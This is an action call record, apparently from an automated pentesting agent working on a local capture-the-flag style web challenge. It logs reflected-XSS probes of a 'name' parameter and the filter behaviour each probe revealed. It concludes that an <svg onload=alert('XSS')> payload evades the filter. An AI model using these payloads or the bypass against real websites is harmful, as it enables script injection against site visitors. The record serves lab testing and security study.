# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"do_http_request GET http://127.0.0.1:33087/page?name=\u003cprobe\u003e","evidence_content":"对 http://127.0.0.1:33087/page?name=\u003cprobe\u003e 做单变量对照（GET，参数反射在 \u003cform\u003e 内、\u003cinput type=text name=name\u003e 之后的 HTML 正文）：\n1) name=xsstest → 回显 \"xsstest\"，页面显示 Failed! Try again!（body 923）\n2) name=xsstest\u003c\u003e\"'\u0026 → 回显 \"xsstest\u003c\u003e\\\"'\u0026\"，特殊字符原样未转义（body 928）\n3) name=\u003cb\u003ehi\u003c/b\u003e → 回显 \"\u003cb\u003ehi\u003cb\u003e\"，正斜杠 / 被剥离（body 924）\n4) name=a/b/c → 回显 \"abc\"，确认 / 被服务端删除（body 919）\n5) name=alert('XSS') 与 name=alert(1) → 原样回显，括号/单引号不受影响（body 928/924）\n6) name=\u003cscript\u003ealert('XSS')\u003c/script\u003e 与 name=\u003cscript\u003ealert('XSS') → 回显仅 \"alert('XSS')\"，\u003cscript\u003e 标签被剥离（body 928）\n7) name=\u003cimg src=x\u003e 与 \u003cimg src=x onerror=alert('XSS')\u003e → name 完全不回显，页面回落到 \"Let the game begin\"（body 926），img 关键字触发整段丢弃\n8) name=\u003csvg onload=alert('XSS')\u003e → 原样回显 \"\u003csvg onload=alert('XSS')\u003e\"（body 941），未被过滤\n9) name=aaaaaaaaaaaaaaaaaaaaaaaaaaaa（28 字符）→ 正常回显，无长度限制\n结论：注入点为 GET /page 的 name 参数，反射上下文为 HTML 正文（form 内），无 CSP；过滤规则为删除 \"/\"、剥离 \u003cscript\u003e、丢弃含 \u003cimg\u003e 的整段输入，\u003csvg onload=...\u003e 未被过滤，构成可执行 XSS 候选。","evidence_id":"recon.name_reflection","identifier":"name_reflection_evidence","tool_call_id":"call_75aa7f1c7a114f988a439cd3","tool_name":"do_http_request"}
```

